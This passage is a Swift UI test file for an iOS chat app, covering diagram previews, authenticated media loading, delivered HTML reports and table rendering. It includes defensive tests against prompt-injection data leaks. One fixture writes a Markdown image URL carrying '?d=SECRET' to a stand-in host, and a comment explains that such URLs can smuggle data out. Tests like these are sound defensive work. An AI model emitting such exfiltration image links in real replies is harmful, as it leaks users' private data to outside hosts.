import SwiftUI
import UIKit
import JavaScriptCore
import WebKit
import XCTest
@testable import Talaria
@testable import TalariaKit

/// TAL-186: an assistant body with server media renders as one Markdown document. Each image the server rewrote,
/// wherever the Markdown puts it, loads through the authenticated transcript loader as the server's item; the
/// App recognizes nothing in the text itself.
@MainActor
final class TranscriptMediaRenderingTests: XCTestCase {
    func testSettledDiagramFencesOfferPreview() async throws {
        let window = try hostWindow(diagramFences(isStreaming: false, projected: true))
        _ = try await requireElement(in: window, label: "Copy code")
        XCTAssertEqual(elements(named: "View image", in: window).count, 1, "Only the annotated SVG fence offers View image")
        XCTAssertEqual(elements(named: "View diagram", in: window).count, 1, "The annotated Mermaid fence offers View diagram")
    }

    func testStreamingDiagramFencesDoNotOfferPreview() async throws {
        let window = try hostWindow(diagramFences(isStreaming: true, projected: true))
        _ = try await requireElement(in: window, label: "Copy code")
        XCTAssertEqual(elements(named: "Copy code", in: window).count, 3, "The source fences are mounted")
        XCTAssertTrue(elements(named: "View image", in: window).isEmpty)
        XCTAssertTrue(elements(named: "View diagram", in: window).isEmpty)
    }

    func testDiagramFencesWithoutServerPreviewDataDoNotOfferPreview() async throws {
        let window = try hostWindow(diagramFences(isStreaming: false, projected: false))
        _ = try await requireElement(in: window, label: "Copy code")
        XCTAssertTrue(elements(named: "View image", in: window).isEmpty, "An older server's SVG stays source-only")
        XCTAssertTrue(elements(named: "View diagram", in: window).isEmpty, "An older server's Mermaid stays source-only")
    }

    func testAClosedFenceInAStreamingReplyDoesNotOfferPreview() async throws {
        let svg = "<svg/><!--\(String(repeating: " ", count: 6_000))-->"
        let source = """
        ```svg
        \(svg)
        ```
        The reply is still streaming.
        """
        let window = try hostWindow(projectingDiagrams([.init(kind: .svg, source: svg)],
                                                     in: StreamingMarkdownRenderer(content: source)))
        _ = try await requireElement(in: window, label: "Copy code")
        XCTAssertTrue(elements(named: "View image", in: window).isEmpty,
                      "A sealed Markdown chunk still belongs to the active reply")
    }

    func testSVGPreviewFitsTheDestination() async throws {
        try await assertSVGPreviewFits(variant: "phone-light")
    }

    func testSVGPreviewFitsTheDarkDestination() async throws {
        try await assertSVGPreviewFits(variant: "phone-dark")
    }

    func testSVGPreviewFitsAtTheLargestTextSize() async throws {
        try await assertSVGPreviewFits(variant: "phone-ax5")
    }

    func testSVGPreviewFitsTheDuoCoverDestination() async throws {
        try await assertSVGPreviewFits(variant: "duo-outer")
    }

    func testSVGPreviewFitsTheDuoInnerDestination() async throws {
        try await assertSVGPreviewFits(variant: "duo-inner")
    }

    /// Each preview's non-persistent web view launches its own WebContent process, 5 to 25 s on a loaded runner against
    /// the 10 s wait (TAL-2800), so the variants check the native web view and the document it was asked to load; only a
    /// screenshot run, which keeps the rendered page as evidence, waits for WebKit to draw it.
    private func assertSVGPreviewFits(variant name: String) async throws {
        let fixture = try FixtureApp([UITestFixtureEnvironment.diagramPreviewsArgument], for: self)
        let variant = try XCTUnwrap(HostedVariant.gallery.first { $0.name == name })
        let preview = TranscriptDiagramPreview(kind: .svg, source: UITestFixtureURLProtocol.previewSVGSource)
        let window = try hostWindow(NavigationStack {
            CodeBlockPreviewView(preview: preview, client: fixture.client)
        }, size: variant.size) {
            $0.preferredContentSizeCategory = variant.textSize
        }
        window.overrideUserInterfaceStyle = variant.style
        let mounted = await awaitCondition {
            guard let web = window.firstSubview(of: WKWebView.self),
                  let coordinator = web.navigationDelegate as? ShowFrameView.Coordinator else { return false }
            return coordinator.navigation != nil && web.bounds.width > 0
        }
        let web = try XCTUnwrap(mounted ? window.firstSubview(of: WKWebView.self) : nil,
                                "The navigation destination issued the SVG document's navigation")
        let coordinator = try XCTUnwrap(web.navigationDelegate as? ShowFrameView.Coordinator)
        XCTAssertEqual(coordinator.requestedURL, ShowFrameView.svgImageURL(UITestFixtureURLProtocol.previewSVGSource),
                       "The destination loads the server's rendered SVG")
        XCTAssertFalse(web.configuration.defaultWebpagePreferences.allowsContentJavaScript)
        XCTAssertEqual(web.bounds.width, variant.size.width, accuracy: 1, "The preview spans the destination's width")
        guard keepsHostedScreenshots else { return }
        let committed = await awaitCondition { web.url == coordinator.requestedURL && !web.isLoading }
        XCTAssertTrue(committed, "The navigation destination committed the SVG document")
        let sizes = try await web.evaluateJavaScript("""
        [document.images[0].naturalWidth, document.images[0].getBoundingClientRect().width, window.innerWidth]
        """)
        let numbers = try XCTUnwrap(sizes as? [Double])
        XCTAssertEqual(numbers.count, 3)
        if numbers.count == 3 {
            XCTAssertGreaterThan(numbers[0], 0, "The SVG decoded into an image")
            XCTAssertEqual(numbers[1], numbers[2], accuracy: 1, "The image fills the destination without horizontal overflow")
            XCTAssertEqual(numbers[2], web.bounds.width, accuracy: 1, "The document's viewport is the web view's width")
        }
        // WebKit can finish loading before its remote layer has painted in the host window.
        _ = try await web.takeSnapshot(configuration: nil)
        attachHostedScreenshot(window, name: "chat-svg-preview-\(name)")
    }

    func testMalformedSVGPreviewPreservesItsSource() async throws {
        let fixture = try FixtureApp([UITestFixtureEnvironment.diagramPreviewsArgument], for: self)
        let session = try await fixture.session()
        let source = UITestFixtureURLProtocol.invalidSVGSource
        let draft = "Keep this draft."
        let copies = recordCopies()
        let window = try hostWindow(fixture.chat(session, initialDraft: draft))
        let code = try await requireElement(in: window, label: source)
        let button = try action("View image", above: code, in: window)
        XCTAssertTrue(HostedAccessibility.activate(button))
        _ = try await requireElement(in: window, label: "Could not preview this image.")
        attachHostedScreenshot(window, name: "chat-invalid-svg")

        let navigation = try XCTUnwrap(HostedAccessibility.navigationController(in: window) {
            $0.viewControllers.count == 3
        }, "The preview is pushed above the chat in its navigation stack")
        XCTAssertNotNil(navigation.popViewController(animated: false))
        let returnedCode = try await requireElement(in: window, label: source)
        let copy = try action("Copy code", above: returnedCode, in: window)
        XCTAssertTrue(HostedAccessibility.activate(copy))
        XCTAssertEqual(copies.last, source)
        _ = try await requireElement(in: window) { $0.accessibilityValue == draft }
    }

    private func action(_ label: String, above source: NSObject, in window: UIWindow) throws -> NSObject {
        try XCTUnwrap(elements(named: label, in: window)
            .filter { $0.accessibilityFrame.midY < source.accessibilityFrame.midY }
            .max { $0.accessibilityFrame.midY < $1.accessibilityFrame.midY }, "Missing \(label) above the code")
    }

    func testMermaidParseErrorAppearsInThePreviewDestination() async throws {
        let fixture = try FixtureApp([UITestFixtureEnvironment.diagramPreviewsArgument], for: self)
        let preview = TranscriptDiagramPreview(kind: .mermaid, source: UITestFixtureURLProtocol.invalidMermaidSource)
        let window = try hostWindow(NavigationStack {
            CodeBlockPreviewView(preview: preview, client: fixture.client)
        })
        _ = try await requireElement(in: window, label: "Expected a Mermaid diagram.")
    }

    private func openPreview(in window: UIWindow, label: String) async throws -> UIViewController {
        let button = try await requireElement(in: window, label: label)
        XCTAssertTrue(HostedAccessibility.activate(button))
        let sheet = await presentedController(in: window, timeout: 10) { controller in
            controller.viewIfLoaded?.window != nil && controller.transitionCoordinator == nil
                && !controller.isBeingPresented && !controller.isBeingDismissed
        }
        return try XCTUnwrap(sheet, "The preview finished presenting")
    }

    private func diagramFences(isStreaming: Bool, projected: Bool) -> some View {
        let svg = ##"<svg viewBox="0 0 120 60"><rect width="120" height="60" fill="#5979bd"/></svg>"##
        let mermaid = "flowchart LR\n  A --> B"
        let markdown = """
        ```SVG example
        \(svg)
        ```

        ```text
        \(svg)
        ```

        ```mermaid
        \(mermaid)
        ```
        """
        let previews: [TranscriptDiagramPreview]? = projected
            ? [.init(kind: .svg, source: svg), .init(kind: .mermaid, source: mermaid)] : nil
        return projectingDiagrams(previews, in: ChatMarkdownView(content: markdown, colorScheme: .light, isStreaming: isStreaming))
    }

    private func projectingDiagrams(_ previews: [TranscriptDiagramPreview]?, in content: some View) -> some View {
        content
            .environment(\.transcriptMediaParagraphImages, TranscriptMediaParagraphImages(
                display: TranscriptDisplayBody(text: "", media: [], diagramPreviews: previews),
                cacheNamespace: "https://example.invalid", loadMediaImage: nil, loadMediaData: nil, onPreviewMedia: nil
            ))
            .chatEnvironmentAction(\.chatOpenCodeBlockPreview) { _ in }
    }

    func testEveryImageTheServerRewroteLoadsThroughTheAuthenticatedLoader() async throws {
        let constructs = ["bold", "list", "quote", "linked", "inline"]
        let media = constructs.map { name in
            TranscriptMediaReference(url: "./api/media?path=%2Ftmp%2F\(name).png&session_id=s1", name: "\(name).png", mime: "image/png", mediaKind: .image)
        }
        let audio = TranscriptMediaReference(url: "./api/media?path=%2Ftmp%2Fclip.mp3&session_id=s1", name: "clip.mp3", mime: "audio/mpeg", mediaKind: .audio)
        let display = TranscriptDisplayBody(text: """
        **before ![Bold](\(media[0].url)) after**

        Plain text ![Inline](\(media[4].url)) around an image.

        - ![List](\(media[1].url))

        > ![Quote](\(media[2].url))

        [![Linked](\(media[3].url))](https://example.invalid/linked)

        Narration: [clip.mp3](\(audio.url))
        """, media: media + [audio])
        let message = ChatMessage(
            role: "assistant",
            content: "**before MEDIA:/tmp/bold.png after** …",
            timestamp: nil,
            messageId: "media-reply",
            displayBody: display
        )
        let loads = LoadRecorder()

        try hostInOwnWindow(MessageBubbleView(
            message: message,
            loadTranscriptMediaImage: { reference in
                loads.record(reference.url)
                return TestPNG.data
            },
            loadTranscriptMediaData: { _ in nil },
            // A fresh namespace: the decoded-image cache must not answer for another test's run.
            transcriptMediaCacheNamespace: "https://example.invalid|\(UUID().uuidString)"
        ), size: CGSize(width: 360, height: 900))

        _ = await awaitCondition { Set(loads.urls) == Set(media.map(\.url)) }
        XCTAssertEqual(Set(loads.urls), Set(media.map(\.url)), "Each construct's image loads as the server's item")
        XCTAssertFalse(loads.urls.contains(audio.url), "Audio renders as a tile, not an inline image")
    }

    /// TAL-971: a paragraph holding inline math still loads its other images through the authenticated loader.
    func testImageBesideInlineMathStillLoads() async throws {
        let image = TranscriptMediaReference(url: "./api/media?path=%2Ftmp%2Fplot.png&session_id=s1", name: "plot.png", mime: "image/png", mediaKind: .image)
        let display = TranscriptDisplayBody(text: "The value $M_S$ is plotted ![Plot](\(image.url)) here.", media: [image])
        let message = ChatMessage(role: "assistant", content: "The value $M_S$ is plotted MEDIA:/tmp/plot.png here.",
                                  timestamp: nil, messageId: "math-media-reply", displayBody: display)
        let loads = LoadRecorder()

        try hostInOwnWindow(MessageBubbleView(
            message: message,
            loadTranscriptMediaImage: { reference in
                loads.record(reference.url)
                return TestPNG.data
            },
            loadTranscriptMediaData: { _ in nil },
            transcriptMediaCacheNamespace: "https://example.invalid|\(UUID().uuidString)"
        ), size: CGSize(width: 360, height: 400))

        let loaded = await awaitCondition { loads.urls == [image.url] }
        XCTAssertTrue(loaded, "The image beside the math loaded \(loads.urls)")
    }

    /// TAL-753: the audio tile's export button keeps the 44 pt minimum touch target around its 15 pt glyph.
    func testAudioExportButtonHasAMinimumTouchTarget() async throws {
        let audio = TranscriptMediaReference(url: "./api/media?path=%2Ftmp%2Fclip.mp3&session_id=s1", name: "clip.mp3", mime: "audio/mpeg", mediaKind: .audio)
        let window = try hostInOwnWindow(
            TranscriptMediaAudioExportView(reference: audio, loadMediaData: { nil }),
            size: CGSize(width: 360, height: 200)
        )

        let button = try await requireElement(in: window, label: "Export audio clip.mp3")
        XCTAssertGreaterThanOrEqual(button.accessibilityFrame.width.rounded(), 44)
        XCTAssertGreaterThanOrEqual(button.accessibilityFrame.height.rounded(), 44)
    }

    /// TAL-2693: the file row's download button keeps the same 44 pt minimum touch target around its 15 pt glyph.
    func testFileDownloadButtonHasAMinimumTouchTarget() async throws {
        let file = TranscriptMediaReference(url: "./api/media?path=%2Ftmp%2Freport.pdf&session_id=s1", name: "report.pdf", mime: "application/pdf", mediaKind: .unsupported)
        let window = try hostInOwnWindow(
            TranscriptMediaFileExportView(reference: file, loadMediaData: { nil }),
            size: CGSize(width: 360, height: 200)
        )

        let button = try await requireElement(in: window, label: "Download report.pdf")
        XCTAssertGreaterThanOrEqual(button.accessibilityFrame.width.rounded(), 44)
        XCTAssertGreaterThanOrEqual(button.accessibilityFrame.height.rounded(), 44)
    }

    func testDeliveredHTMLTracksTheLiveTheme() async throws {
        let server = try reportServer()
        let state = ReportState()
        let window = try hostWindow(reportTranscript(server: server, state: state))
        let web = try await mountedReport(in: window)
        let coordinator = try XCTUnwrap(web.navigationDelegate as? ShowFrameView.Coordinator)
        let firstNavigation = try XCTUnwrap(coordinator.navigation)
        let light = try XCTUnwrap(reportTheme(coordinator.requestedURL))
        XCTAssertEqual(light["--background"], "#ffffff")
        XCTAssertEqual(light["--foreground"], "#000000")
        try await captureReport(in: window, name: "delivered-html-phone-light")

        state.dark = true
        let reloaded = await awaitCondition {
            guard let navigation = coordinator.navigation else { return false }
            return navigation !== firstNavigation && self.reportTheme(coordinator.requestedURL)?["--background"] == "#000000"
        }
        XCTAssertTrue(reloaded, "The visible report reloaded for the dark App theme")
        let dark = try XCTUnwrap(reportTheme(coordinator.requestedURL))
        XCTAssertEqual(dark["--foreground"], "#ffffff")
        let allowed = Set([
            "--background", "--foreground", "--card", "--muted", "--muted-foreground", "--border",
            "--primary", "--primary-foreground", "--font-sans", "--font-mono",
        ])
        XCTAssertEqual(Set(light.keys), allowed)
        XCTAssertEqual(Set(dark.keys), allowed)
        try await captureReport(in: window, name: "delivered-html-phone-dark")
    }

    func testAnOffscreenDeliveredReportReleasesItsWebView() async throws {
        let reportHeight: CGFloat = 3_600
        let server = try reportServer(height: Int(reportHeight))
        let state = ReportState()
        let window = try hostWindow(reportTranscript(server: server, state: state))
        let web = try await mountedReport(in: window)
        let coordinator = try XCTUnwrap(web.navigationDelegate as? ShowFrameView.Coordinator)
        let resize = try XCTUnwrap(coordinator.onHeight)
        // Drive the frame's resize callback with a long document height while WebKit starts.
        resize(reportHeight)
        let measured = await awaitCondition { web.bounds.height > 320 }
        XCTAssertTrue(measured, "The report replaced its initial height with the measured document height")
        XCTAssertEqual(web.bounds.height, 3 * window.safeAreaLayoutGuide.layoutFrame.height, accuracy: 1)

        let scroll = try XCTUnwrap(window.firstView(ofType: UIScrollView.self) { $0.isScrollEnabled })
        let reportBottom = web.convert(web.bounds, to: scroll).maxY
        let destination = reportBottom + 1
        let canReachDestination = await awaitCondition {
            scroll.contentSize.height + scroll.adjustedContentInset.bottom - scroll.bounds.height >= destination
        }
        guard canReachDestination else {
            XCTFail("The transcript has not laid out enough content to scroll past the report")
            return
        }
        scroll.setContentOffset(CGPoint(x: scroll.contentOffset.x, y: destination), animated: false)
        let released = await awaitCondition {
            scroll.bounds.minY > reportBottom && web.window == nil && web.navigationDelegate == nil
        }
        XCTAssertGreaterThan(scroll.bounds.minY, reportBottom, "The native viewport moved past the report")
        XCTAssertTrue(released, "The App removed the off-screen web view and detached its delegate")
        XCTAssertNil(window.firstSubview(of: WKWebView.self))
        XCTAssertNil(coordinator.navigation, "Teardown dropped the App's navigation handle")
        XCTAssertNil(coordinator.openLink, "Teardown detached the report's actions")
        XCTAssertNil(coordinator.onHeight, "Teardown detached the report's sizing callback")
    }

    func testDeliveredReportExpandsInTheMediaSheet() async throws {
        let server = try reportServer()
        let window = try hostWindow(reportTranscript(server: server, state: ReportState()))
        let sheet = try await openReport(in: window)
        let web = try await mountedReport(in: sheet.view)
        XCTAssertTrue(web.scrollView.isScrollEnabled)
        try await captureReport(in: window, frameRoot: sheet.view, name: "delivered-html-expanded")
    }

    func testExpandedReportRequestsTheOriginalHTMLOnDemand() async throws {
        let server = try reportServer()
        let state = ReportState()
        let window = try hostWindow(reportTranscript(server: server, state: state))
        let sheet = try await openReport(in: window)
        _ = try await mountedReport(in: sheet.view)
        XCTAssertFalse(server.requests.contains { $0.path.hasPrefix("/api/media?") })
        let export = try await requireElement(in: window, label: "Export media")
        try await captureReport(in: window, frameRoot: sheet.view, name: "delivered-html-expanded-export-action")
        XCTAssertTrue(HostedAccessibility.activate(export))
        let failed = await awaitCondition { state.mediaError != nil }
        XCTAssertTrue(failed, "The App received the original-file failure")
        XCTAssertEqual((state.mediaError as? APIError)?.privacySafeLogCategory, "http.404")
        XCTAssertEqual(server.requests.filter { $0.path.hasPrefix("/api/media?") }.map(\.path),
                       ["/api/media?path=%2Ftalaria-contract%2Fout%2Fsummary.html&session_id=contract-media-session"])
        window.rootViewController?.dismiss(animated: false)
        let dismissed = await awaitCondition { window.rootViewController?.presentedViewController == nil }
        XCTAssertTrue(dismissed, "The export alert and preview finished dismissing before teardown")
    }

    private func openReport(in window: UIWindow) async throws -> UIViewController {
        _ = try await mountedReport(in: window)
        return try await openPreview(in: window, label: "Expand report")
    }

    func testStreamingDeliveredHTMLKeepsTheDownloadRow() async throws {
        let state = ReportState()
        let window = try hostWindow(reportTranscript(state: state, streaming: true))
        _ = try await requireElement(in: window, label: "Download summary.html")
        XCTAssertEqual(state.previewLookups, 0, "Streaming never resolves the report preview")
        XCTAssertNil(window.firstSubview(of: WKWebView.self))
        attachHostedScreenshot(window, name: "delivered-html-download-row")
    }

    /// Each report's web view launches its own WebContent process, 5 to 25 s on a loaded runner against the 10 s wait
    /// (TAL-2800), so both refusals are checked at their owners without the document: the report's navigation delegate
    /// and the click bridge it injects, run in JavaScriptCore.
    func testDeliveredReportRefusesScriptedLinksAndTopFrameNavigation() async throws {
        let server = try reportServer()
        let window = try hostWindow(reportTranscript(server: server, state: ReportState()))
        let web = try await mountedReport(in: window)
        let coordinator = try XCTUnwrap(web.navigationDelegate as? ShowFrameView.Coordinator)
        let outside = try XCTUnwrap(URL(string: "/outside", relativeTo: coordinator.requestedURL)?.absoluteURL)
        for type in [WKNavigationType.linkActivated, .other] {
            let policy = await coordinator.webView(web, decidePolicyFor: TopFrameNavigation(outside, type: type))
            XCTAssertEqual(policy, .cancel, "The report navigated its top frame by \(type.rawValue)")
        }

        let bridge = try XCTUnwrap(web.configuration.userContentController.userScripts.first?.source)
        let context = try XCTUnwrap(JSContext())
        context.evaluateScript("""
        var posted = [], listeners = {}, window = this, location = {}, document = { baseURI: 'http://127.0.0.1/' };
        window.webkit = { messageHandlers: { report: { postMessage: message => posted.push(message.link) } } };
        window.addEventListener = (type, listener) => { listeners[type] = listener; };
        class Element { closest() { return this; } getAttribute() { return '/outside'; } }
        class URL { constructor(href, base) { this.href = base + href.slice(1); } }
        function click(isTrusted) {
          const event = { target: new Element(), isTrusted, prevented: false, preventDefault() { this.prevented = true; } };
          listeners.click(event);
          return [event.prevented, posted.length];
        }
        """)
        context.evaluateScript(bridge)
        XCTAssertNil(context.exception, "\(context.exception?.toString() ?? "")")
        XCTAssertEqual(context.evaluateScript("click(false)").toArray() as? [AnyHashable], [true, 0],
                       "A scripted click must not reach the App's link handler")
        XCTAssertEqual(context.evaluateScript("click(true)").toArray() as? [AnyHashable], [true, 1],
                       "A tapped link reaches the App's link handler")
        XCTAssertEqual(context.evaluateScript("posted[0]").toString(), "http://127.0.0.1/outside")
    }

    func testDeliveredReportFitsTheAccessibilityPhoneLayout() async throws {
        try await assertReportFits(variant: "phone-ax5")
    }

    func testDeliveredReportFitsTheDuoOuterLayout() async throws {
        try await assertReportFits(variant: "duo-outer")
    }

    func testDeliveredReportFitsTheDuoInnerLayout() async throws {
        try await assertReportFits(variant: "duo-inner")
    }

    private func assertReportFits(variant name: String) async throws {
        let variant = try XCTUnwrap(HostedVariant.gallery.first { $0.name == name })
        let server = try reportServer()
        let state = ReportState()
        state.dark = variant.style == .dark
        let window = try hostWindow(reportTranscript(server: server, state: state), size: variant.size) {
            $0.preferredContentSizeCategory = variant.textSize
        }
        let web = try await mountedReport(in: window)
        XCTAssertEqual(web.bounds.width, variant.size.width - 32, accuracy: 1)
        let expand = try await requireElement(in: window, label: "Expand report")
        XCTAssertGreaterThanOrEqual(expand.accessibilityFrame.width.rounded(), 44)
        try await captureReport(in: window, name: "delivered-html-\(name)")
    }

    private func mountedReport(in root: UIView) async throws -> WKWebView {
        let mounted = await awaitCondition {
            guard let web = root.firstSubview(of: WKWebView.self),
                  let coordinator = web.navigationDelegate as? ShowFrameView.Coordinator else { return false }
            return coordinator.navigation != nil && coordinator.requestedURL?.path == "/workspace-preview/example-grant/summary.html"
        }
        return try XCTUnwrap(mounted ? root.firstSubview(of: WKWebView.self) : nil, "The hosted report scheduled its preview")
    }

    private func loadedReport(in root: UIView) async throws -> WKWebView {
        let web = try await mountedReport(in: root)
        let coordinator = try XCTUnwrap(web.navigationDelegate as? ShowFrameView.Coordinator)
        let loaded = await awaitCondition { web.url != nil && web.url == coordinator.requestedURL && !web.isLoading }
        return try XCTUnwrap(loaded ? web : nil, "The report committed its document")
    }

    private func captureReport(in window: UIWindow, frameRoot: UIView? = nil, name: String) async throws {
        guard keepsHostedScreenshots else { return }
        _ = try await loadedReport(in: frameRoot ?? window)
        attachHostedScreenshot(window, name: name)
    }

    private func reportTheme(_ url: URL?) -> [String: String]? {
        guard let url, let raw = URLComponents(url: url, resolvingAgainstBaseURL: false)?
            .queryItems?.first(where: { $0.name == "theme" })?.value else { return nil }
        return try? JSONDecoder().decode([String: String].self, from: Data(raw.utf8))
    }

    private func reportServer(height: Int = 200) throws -> LoopbackHTTPServer {
        try LoopbackHTTPServer { request in
            guard let url = URLComponents(string: request.path),
                  url.path == "/workspace-preview/example-grant/summary.html",
                  let theme = url.queryItems?.first(where: { $0.name == "theme" })?.value,
                  let values = try? JSONDecoder().decode([String: String].self, from: Data(theme.utf8)),
                  let background = values["--background"], let foreground = values["--foreground"]
            else { return .init(status: 404) }
            let html = """
            <!doctype html><html><head><meta name="viewport" content="width=device-width, initial-scale=1"><title>Release report</title>
            <style>
            :where(:root) { --background: \(background); --foreground: \(foreground); }
            body { background: var(--background); color: var(--foreground); font-family: system-ui; margin: 12px; min-height: \(height)px }
            a { color: inherit }
            </style></head><body>
            <h2>Release report</h2><p>App, Web and Relay checks passed.</p>
            <a href="/outside">Read the release notes</a>
            </body></html>
            """
            return .init(status: 200, headers: [
                "Content-Type": "text/html; charset=utf-8",
                "Content-Security-Policy": "sandbox allow-scripts allow-popups; default-src 'self' 'unsafe-inline' data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'",
            ], body: Data(html.utf8))
        }
    }

    private func reportTranscript(server: LoopbackHTTPServer? = nil, state: ReportState, streaming: Bool = false) throws -> some View {
        let report = String(decoding: try sharedContractFixture("delivered-html-media"), as: UTF8.self)
        let decoder = JSONDecoder()
        decoder.keyDecodingStrategy = .convertFromSnakeCase
        let message = try decoder.decode(ChatMessage.self, from: Data("""
        {"role":"assistant","content":"Report ready.","_display_content":"Report ready.","_media":[\(report)]}
        """.utf8))
        let baseURL = server?.baseURL ?? URL(string: "http://127.0.0.1:0")!
        return ReportTranscript(message: message, client: APIClient(baseURL: baseURL), state: state, streaming: streaming)
    }
}

@MainActor @Observable
private final class ReportState {
    var dark = false
    var openedLinks: [URL] = []
    @ObservationIgnored var mediaError: Error?
    @ObservationIgnored var previewLookups = 0
}

private struct ReportTranscript: View {
    let message: ChatMessage
    let client: APIClient
    let state: ReportState
    let streaming: Bool
    @State private var selected: TranscriptMediaPreviewItem?

    var body: some View {
        ScrollView {
            VStack {
                MessageBubbleView(message: message, loadTranscriptMediaData: { _ in nil }, onPreviewTranscriptMedia: {
                    selected = TranscriptMediaPreviewItem(reference: $0)
                }, isStreaming: streaming)
                .padding()
                Color.clear.frame(height: 20_000)
            }
        }
        .environment(\.colorScheme, state.dark ? .dark : .light)
        .background(state.dark ? Color.black : Color.white)
        .environment(\.chatTranscriptMedia, ChatTranscriptMedia(
            cacheNamespace: "", loadImage: { _ in nil }, loadData: { _ in nil }, preview: { _ in },
            htmlPreviewURL: {
                state.previewLookups += 1
                return client.transcriptHTMLPreviewURL(for: $0)
            }
        ))
        .transcriptLinks { url in state.openedLinks.append(url); return .handled }
        .sheet(item: $selected) { item in
            TranscriptMediaPreviewView(server: client.baseURL, item: item, reportURL: client.transcriptHTMLPreviewURL(for: item.reference),
                                       onReportLink: { state.openedLinks.append($0) }, onAPIError: { state.mediaError = $0 })
        }
    }
}

/// TAL-2582: a streaming reply is raw Markdown the server has not rewritten yet. A remote image in it never loads by
/// itself, since its URL can carry data a prompt injection put there; it shows as a link named by its alt text, as the
/// server's display text shows it once the reply settles. Server media and an inline `data:` image still load.
@MainActor
final class RemoteMarkdownImageTests: XCTestCase {
    private func registerRemoteHost() -> String {
        let host = "remote-\(UUID().uuidString.lowercased()).example.com"
        RemoteImageRequests.start(host: host)
        addTeardownBlock { RemoteImageRequests.stop(host: host) }
        return host
    }

    func testStreamedRemoteImageShowsAsALinkAndIsNeverRequested() async throws {
        let host = registerRemoteHost()
        let window = try hostInOwnWindow(
            MarkdownRenderer(content: """
            The page asked for its chart:

            ![x](https://\(host)/a.png?d=SECRET)

            And a badge ![y](https://\(host)/b.png) inside a sentence, and a dot:

            ![dot](\(TestPNG.dataURL))

            # Heading ![h](https://\(host)/h.png)

            | Cell |
            | --- |
            | ![t](https://\(host)/t.png) |
            """, isStreaming: true),
            size: CGSize(width: 360, height: 800)
        )

        // A paragraph, a line of text, a heading and a table cell each draw their text through one view.
        for label in ["x", "y", "h", "t"] {
            let link = await awaitElement(in: window) { $0.accessibilityLabel == label && $0.accessibilityTraits.contains(.link) }
            XCTAssertNotNil(link, "The remote image \(label) shows as a link")
        }
        let dot = await awaitElement(in: window, label: "dot")
        XCTAssertTrue(dot?.accessibilityTraits.contains(.image) == true, "The data image still renders")
        XCTAssertEqual(RemoteImageRequests.urls(forHost: host), [], "Nothing is requested from example.com")
        attachHostedScreenshot(window, name: "streamed-remote-images")
    }

    /// A body the server rewrote keeps loading its own media through the authenticated loader beside a remote image.
    func testServerMediaStillLoadsBesideARemoteImage() async throws {
        let host = registerRemoteHost()
        let server = TranscriptMediaReference(url: "./api/media?path=%2Ftmp%2Fchart.png&session_id=s1", name: "chart.png", mime: "image/png", mediaKind: .image)
        let relayed = TranscriptMediaReference(url: "./api/remote-image?id=3445fe4e07acfe4b73f54106bd5f9507", name: "cat.png", mime: "image/png", mediaKind: .image)
        let display = TranscriptDisplayBody(text: """
        ![Chart](\(server.url))

        ![Cat](\(relayed.url))

        ![z](https://\(host)/c.png)
        """, media: [server, relayed])
        let loads = LoadRecorder()
        let window = try hostInOwnWindow(
            TranscriptMediaContentView(
                markdown: display.text,
                display: display,
                cacheNamespace: "https://example.invalid|\(UUID().uuidString)",
                loadMediaImage: { reference in
                    loads.record(reference.url)
                    return TestPNG.data
                },
                loadMediaData: { _ in nil },
                onPreviewMedia: nil,
                isStreaming: false
            ),
            size: CGSize(width: 360, height: 700)
        )

        _ = await awaitCondition { Set(loads.urls) == [server.url, relayed.url] }
        XCTAssertEqual(Set(loads.urls), [server.url, relayed.url], "Server media loads as the server's items")
        let link = await awaitElement(in: window) { $0.accessibilityLabel == "z" && $0.accessibilityTraits.contains(.link) }
        XCTAssertNotNil(link, "The remote image shows as a link")
        XCTAssertEqual(RemoteImageRequests.urls(forHost: host), [], "Nothing is requested from example.com")
        attachHostedScreenshot(window, name: "server-media-beside-remote-image")
    }
}

/// A per-test host stub for remote image links: it records each request to its registered host and answers it
/// with the test PNG, so a remote image that loads is seen rather than reaching the network.
private final class RemoteImageRequests: URLProtocol {
    private static let recordedByHost = LockedTestValue<[String: [URL]]>([:])

    static func start(host: String) {
        recordedByHost.value[host] = []
        URLProtocol.registerClass(RemoteImageRequests.self)
    }

    static func stop(host: String) {
        recordedByHost.value.removeValue(forKey: host)
        if recordedByHost.value.isEmpty {
            URLProtocol.unregisterClass(RemoteImageRequests.self)
        }
    }

    static func urls(forHost host: String) -> [URL] {
        recordedByHost.value[host] ?? []
    }

    override class func canInit(with request: URLRequest) -> Bool {
        request.url?.host.map { recordedByHost.value[$0] != nil } == true
    }

    override class func canonicalRequest(for request: URLRequest) -> URLRequest { request }

    override func startLoading() {
        guard let url = request.url, let host = url.host else { return }
        Self.recordedByHost.value[host]?.append(url)
        let response = HTTPURLResponse(url: url, statusCode: 200, httpVersion: nil, headerFields: ["Content-Type": "image/png"])!
        client?.urlProtocol(self, didReceive: response, cacheStoragePolicy: .notAllowed)
        client?.urlProtocol(self, didLoad: TestPNG.data)
        client?.urlProtocolDidFinishLoading(self)
    }

    override func stopLoading() {}
}

@MainActor
private final class LoadRecorder {
    private(set) var urls: [String] = []
    func record(_ url: String) { urls.append(url) }
}

private enum TestPNG {
    static let data: Data = UIGraphicsImageRenderer(size: CGSize(width: 24, height: 16)).pngData { context in
        UIColor.systemTeal.setFill()
        context.fill(CGRect(x: 0, y: 0, width: 24, height: 16))
    }
    static let dataURL = "data:image/png;base64,\(data.base64EncodedString())"
}

/// TAL-772: a table wider than the chat fades only the edge that hides columns, as the composer strip does. The
/// header rule runs the table's full width, so its ink at each visible edge shows whether that edge fades.
@MainActor
final class ChatMarkdownTableEdgeFadeTests: XCTestCase {
    func testWideTableFadesTheEdgesThatHideColumns() throws {
        let table = try hostTable(columns: 7)
        XCTAssertGreaterThan(table.scroll.contentSize.width, table.scroll.bounds.width + 100, "The fixture overflows")

        var rule = try headerRule(in: table)
        XCTAssertGreaterThan(rule.leading, rule.middle * 0.7, "At rest the leading edge shows its column")
        XCTAssertLessThan(rule.trailing, rule.middle * 0.4, "At rest the trailing edge fades")
        attachHostedScreenshot(table.window, name: "wide-table-at-rest")

        table.scroll.setContentOffset(
            CGPoint(x: (table.scroll.contentSize.width - table.scroll.bounds.width) / 2, y: 0), animated: false
        )
        rule = try headerRule(in: table)
        XCTAssertLessThan(rule.leading, rule.middle * 0.4, "Mid-scroll the leading edge fades")
        XCTAssertLessThan(rule.trailing, rule.middle * 0.4, "Mid-scroll the trailing edge fades")
        attachHostedScreenshot(table.window, name: "wide-table-mid-scroll")
    }

    func testTableThatFitsHasNoFade() throws {
        let table = try hostTable(columns: 2)
